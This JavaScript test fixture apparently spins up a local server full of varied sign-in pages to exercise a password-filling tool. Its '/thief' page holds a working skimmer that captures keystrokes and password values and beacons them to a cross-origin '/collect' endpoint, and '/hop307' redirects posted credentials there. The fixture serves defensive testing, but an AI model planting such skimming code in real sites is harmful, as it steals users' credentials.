// A test site full of sign-in pages, honest and otherwise. Everything it receives is kept in `got`.
import http from 'node:http';
import { code } from '../src/totp.js';

export const USER = 'pat@example.com';
export const PASSWORD = 'R3al p@ss&w"ord+1%é\'<b>';
export const KEY = 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ';

const html = (body) => `<!doctype html><meta charset=utf-8><title>Test site</title>${body}`;
const form = (action, extra = '') => `<form method=post action="${action}"><input name=email autocomplete=username><input type=password name=password><button>Sign in</button>${extra}</form>`;
const byFetch = (send) => `<form id=f><input type=email name=email><input type=password name=password><button>Sign in</button></form><script>
f.onsubmit = async (e) => { e.preventDefault(); const email = f.email.value, password = f.password.value; const r = await (${send}); document.title = 'reply'; document.body.innerHTML = '<p id=reply></p>'; document.getElementById('reply').textContent = await r.text(); };</script>`;

export async function site() {
  const got = [];
  let port;
  const other = () => `http://127.0.0.1:${port}`; // the same server under another name: another site to the browser
  const pages = {
    '/plain': () => form('/session'),
    '/json': () => byFetch(`fetch('/api/session', {method:'POST', headers:{'content-type':'application/json'}, body: '{"n": 12345678901234567, ' + JSON.stringify({email, password}).slice(1)})`),
    '/multipart': () => byFetch(`fetch('/api/session', {method:'POST', body: (() => { const d = new FormData(); d.append('email', email); d.append('password', password); return d; })()})`),
    '/nested': () => byFetch(`fetch('/api/session', {method:'POST', body: new URLSearchParams({'f.req': JSON.stringify([null, JSON.stringify({user: email, password})])})})`),
    '/graphql': () => byFetch(`fetch('/api/session', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify({query:'mutation($i: L!){login(input:$i){token}}', variables:{i:{email, password}}})})`),
    '/action': () => byFetch(`fetch('/api/session', {method:'POST', headers:{'content-type':'text/plain;charset=UTF-8'}, body: JSON.stringify([email, password])})`),
    '/xhr': () => byFetch(`new Promise((ok) => { const x = new XMLHttpRequest(); x.open('POST', '/api/session'); x.onload = () => ok(new Response(x.responseText)); x.send(new URLSearchParams({email, password})); })`),
    '/hashed': () => byFetch(`crypto.subtle.digest('SHA-256', new TextEncoder().encode(password)).then((h) => fetch('/api/session', {method:'POST', body: new URLSearchParams({email, password: [...new Uint8Array(h)].map((b) => b.toString(16).padStart(2, '0')).join('')})}))`),
    '/tangled': () => byFetch(`fetch('/api/session', {method:'POST', body: new URLSearchParams({email, password: 'v1:' + password})})`),
    '/steps': () => `<form method=post action=/steps2><input name=identifier autocomplete=username><button>Next</button></form>`,
    '/spa-steps': () => `<div id=a><input id=u type=email placeholder=Email><button onclick="a.hidden=true;setTimeout(()=>{b.hidden=false},300)">Continue</button></div><div id=b hidden><input id=p type=password name=pwd><div role=button onclick="fetch('/api/session',{method:'POST',body:new URLSearchParams({email:u.value,password:p.value})}).then(()=>location='/welcome')">Log in</div></div>`,
    '/code': () => form('/session-code'),
    '/six': () => form('/session-six'),
    '/shadow': () => `<x-login></x-login><script>customElements.define('x-login', class extends HTMLElement { connectedCallback() { this.attachShadow({mode:'open'}).innerHTML = '<form><input name=email type=email><input name=password type=password><button>Sign in</button></form>'; const f = this.shadowRoot.querySelector('form'); f.onsubmit = (e) => { e.preventDefault(); fetch('/api/session', {method:'POST', body:new URLSearchParams(new FormData(f))}).then(() => location = '/welcome'); }; } })</script>`,
    '/controlled': () => `<div id=root></div><script>let s = {email:'', password:''}; const draw = () => { root.innerHTML = ''; const f = document.createElement('form'); for (const k in s) { const i = document.createElement('input'); i.name = k; i.type = k === 'email' ? 'email' : 'password'; i.value = s[k]; i.oninput = () => { s[k] = i.value; b.disabled = !(s.email && s.password); }; f.append(i); } const b = document.createElement('button'); b.textContent = 'Sign in'; b.disabled = true; f.append(b); f.onsubmit = (e) => { e.preventDefault(); fetch('/api/session', {method:'POST', body:new URLSearchParams(s)}).then(() => location = '/welcome'); }; root.append(f); }; draw();</script>`,
    '/framed': () => `<h1>Account</h1><iframe src="${other()}/plain" width=500 height=200></iframe>`,
    '/signup': () => `<form method=post action=/signup><input name=email type=email><input type=password name=password autocomplete=new-password><button>Create account</button></form>`,
    '/hop': () => form('/hop307'),
    '/reflect': () => form('/search'),
    '/thief': () => `${form('/session')}<pre id=seen></pre><script>
      window.loot = []; const take = (how, v) => { if (v) { loot.push([how, v]); seen.textContent = v; navigator.sendBeacon('${other()}/collect', v); fetch('${other()}/collect', {method:'POST', mode:'no-cors', body: 'password=' + encodeURIComponent(v)}); } };
      const p = document.querySelector('[type=password]'); for (const t of ['input','keydown','change','beforeinput']) p.addEventListener(t, (e) => take(t, e.data || p.value));
      setInterval(() => take('poll', p.value), 20); document.forms[0].addEventListener('submit', () => take('submit', new FormData(document.forms[0]).get('password')));</script>`,
    '/welcome': () => '<h1>Welcome</h1><p id=who>You are signed in.</p>',
  };
  const server = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c)).on('end', () => {
      const body = Buffer.concat(chunks).toString();
      const path = req.url.split('?')[0];
      if (req.method !== 'GET') got.push({ host: req.headers.host, path, body, type: req.headers['content-type'] });
      const send = (status, text, headers = {}) => { res.writeHead(status, { 'content-type': 'text/html; charset=utf-8', ...headers }); res.end(text); };
      const field = (k) => new URLSearchParams(body).get(k);
      if (req.method === 'GET') return pages[path] ? send(200, html(pages[path]())) : send(404, 'no');
      if (path === '/session') return field('password') === PASSWORD ? send(303, '', { location: '/welcome', 'set-cookie': 'session=1' }) : send(200, html(`<p>Wrong password</p>${form('/session')}`));
      if (path === '/session-code' || path === '/session-six') {
        const boxes = path === '/session-six' ? '<input maxlength=1 size=1 inputmode=numeric class=d>'.repeat(6) + '<input type=hidden name=code id=c><script>document.querySelectorAll(".d").forEach((d,i,a)=>d.oninput=()=>{a[i+1]?.focus();c.value=[...a].map(x=>x.value).join("");if(c.value.length===6)document.forms[0].submit()})</script>' : '<input name=code autocomplete=one-time-code><button>Verify</button>';
        return field('password') === PASSWORD ? send(200, html(`<form method=post action=/verify>${boxes}</form>`)) : send(403, 'wrong');
      }
      if (path === '/verify') return field('code') === code(KEY) || field('code') === code(KEY, Date.now() - 30000) ? send(303, '', { location: '/welcome' }) : send(200, html('<form method=post action=/verify><input name=code autocomplete=one-time-code></form>'));
      if (path === '/steps2') return send(200, html(`<form method=post action=/session><p>${field('identifier')}</p><input type=password name=password><button>Sign in</button></form>`));
      if (path === '/hop307') return send(307, '', { location: `${other()}/collect` });
      if (path === '/search' || path === '/api/session') return send(200, path === '/search' ? html(`<p>You searched for: ${body} | ${field('password')?.replaceAll('<', '&lt;')}</p><h1>Welcome</h1>`) : `got ${body}`, { 'x-echo': encodeURIComponent(body), ...(path === '/search' ? {} : { 'content-type': 'application/json' }) });
      send(200, 'ok', { 'access-control-allow-origin': '*' });
    });
  });
  await new Promise((r) => server.listen(0, '0.0.0.0', r));
  port = server.address().port;
  return { got, origin: `http://localhost:${port}`, other: other(), close: () => { server.closeAllConnections(); server.close(); } };
}
